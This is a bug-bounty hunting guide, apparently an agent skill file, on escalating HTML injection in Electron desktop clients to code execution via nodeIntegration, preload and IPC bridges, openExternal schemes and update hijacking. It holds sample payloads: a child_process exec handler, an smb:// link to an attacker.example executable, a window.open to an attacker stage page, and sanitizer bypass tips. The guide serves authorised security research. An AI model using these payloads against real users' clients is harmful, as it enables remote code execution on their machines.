---
name: hunt-electron-desktop
description: Hunting skill for Electron and other web-technology desktop clients (chat, notes, sync, IDE, wallet apps) — HTML injection in rendered content escalated to RCE through nodeIntegration, disabled contextIsolation or sandbox, over-powerful preload bridges and IPC handlers, shell.openExternal and custom URL schemes without scheme allowlists (file:, smb:, ms-* handlers), navigation and window.open to privileged windows, subframe security preferences, download path traversal, DLL/library preloading and installer/update hijacking. Includes asar extraction and static review of BrowserWindow options. Built from 19 cited HackerOne reports in the knowledge base.
sources: hackerone_public, kb_corpus, electron_security_docs
report_count: 19
---

## Crown Jewel Targets

Desktop clients that render **content from other users or servers**: chat, email, notes,
file sync, project tools, IDEs, wallets. A single HTML injection in a message becomes code
execution on every recipient's machine when the renderer is over-privileged — the
disclosed reports are almost all that chain.

## Attack Surface Signals

- Electron: `resources/app.asar`, `electron` in the user agent, devtools available.
- `BrowserWindow`/`webPreferences` with `nodeIntegration: true`,
  `contextIsolation: false`, `sandbox: false`, `webSecurity: false`,
  `nodeIntegrationInSubFrames: true`, `enableRemoteModule`.
- Preload scripts exposing `ipcRenderer`, `require`, `shell`, `fs`, or generic
  `invoke(channel, …)` via `contextBridge.exposeInMainWorld`.
- `shell.openExternal(url)` on link clicks; `setWindowOpenHandler` absent or permissive;
  `will-navigate` not handled.
- Custom protocol registration (`app.setAsDefaultProtocolClient`), file associations.
- Electron version (old Chromium = known renderer exploits).

## Step-by-Step Hunting Methodology

1. **Extract and read.** `npx asar extract app.asar out/`; grep `webPreferences`,
   `preload`, `openExternal`, `ipcMain.handle`, `ipcMain.on`, `setAsDefaultProtocolClient`,
   `will-navigate`, `setWindowOpenHandler`. Note the Electron version.
2. **Find injection.** Test every server- or user-controlled string the client renders:
   messages, names, notifications, server address fields, markdown, link previews, file
   names. HTML injection is the precondition.
3. **Measure the renderer.** With injection, check `typeof require`, `typeof process`,
   preload globals, and `window.top` reachability. With `nodeIntegration`, it is RCE
   directly.
4. **Preload and IPC.** For each exposed function and each `ipcMain` handler, ask what an
   attacker can pass: file paths, URLs, commands, channel names.
5. **openExternal and schemes.** Click links with `file:///C:/Windows/System32/calc.exe`,
   `smb://attacker/share/x.exe`, `ms-msdt:`, `search-ms:`, `ms-officecmd:`, and the app's
   own scheme; check whether any opens without confirmation.
6. **Navigation.** Can injected content navigate the main window (or open a new
   window) to an attacker page that inherits privileged preferences?
7. **Protocol handler entry.** Invoke the app's own URL scheme from a web page with
   crafted parameters (`app://open?path=..`, `--` argument injection on Windows).
8. **Filesystem.** Downloads with server-chosen names (`../`), libraries and configs
   loaded from the working directory, writable install directories, update channels over
   HTTP or without signature checks.
9. **Prove with a benign command** (`calc`, `id > /tmp/cbh`), on your own machine.

## Payload & Detection Patterns

```html
<img src=x onerror="require('child_process').exec('calc')">          <!-- nodeIntegration -->
<a href="file:///C:/Windows/System32/calc.exe">doc</a>                  <!-- openExternal -->
<a href="smb://attacker.example/share/payload.exe">doc</a>
<script>window.open('https://attacker.example/stage2')</script>          <!-- inherits prefs? -->
```

```bash
npx asar extract app.asar out && grep -rnE "nodeIntegration|contextIsolation|sandbox|openExternal|exposeInMainWorld|ipcMain\.(handle|on)" out | grep -v node_modules
```

## Common Root Causes

- Legacy `nodeIntegration` and disabled isolation kept for convenience.
- Preloads exposing generic primitives (`invoke(anyChannel)`, `openExternal(anyUrl)`,
  `readFile(anyPath)`).
- Link handling that trusts any URL scheme.
- Content sanitization weaker on desktop than on the web client.
- Unsigned or HTTP update feeds; DLL search order.

## Bypass Techniques

- Sanitizer on messages → injection via names, previews, notifications, server-provided
  HTML.
- Scheme blocklist → other dangerous schemes or case/encoding variants.
- `contextIsolation` on → abuse the preload's exposed functions instead.
- Fix in one window → other windows (settings, about, update, popups) with old options.

## Gate 0 Validation

1. Version and platform of the client; the exact injection point.
2. A benign command executed on your own machine from content sent by a second account.
3. User interaction required (none, one click, confirmation dialog).
4. No payloads delivered to real users.

## Real Impact Examples

### Scenario A: message to code execution
A chat desktop client rendered attacker-controlled content in a renderer whose privileges
allowed reaching the OS; a crafted message led to code execution
(<https://hackerone.com/reports/783877>). A later report bypassed a similar fix in another
client (<https://hackerone.com/reports/843171>) — retest fixes with `fix-retest`.

### Scenario B: openExternal without an allowlist
Links in content were passed to `shell.openExternal`; a `file:` or remote share link
launched an executable (<https://hackerone.com/reports/924151>).

## Related Skills & Chains

- `hunt-xss`, `hunt-html-injection` — the first link of the chain.
- `hunt-browser-extension` — the same privileged-renderer problem in the browser.
- `hunt-mobile-webview-deeplink` — bridges and URL schemes on mobile.
- `hunt-crypto-misuse` — update signatures and certificate checks.
- `audit-oss-library` — framework-level bugs (Electron, Chromium versions).
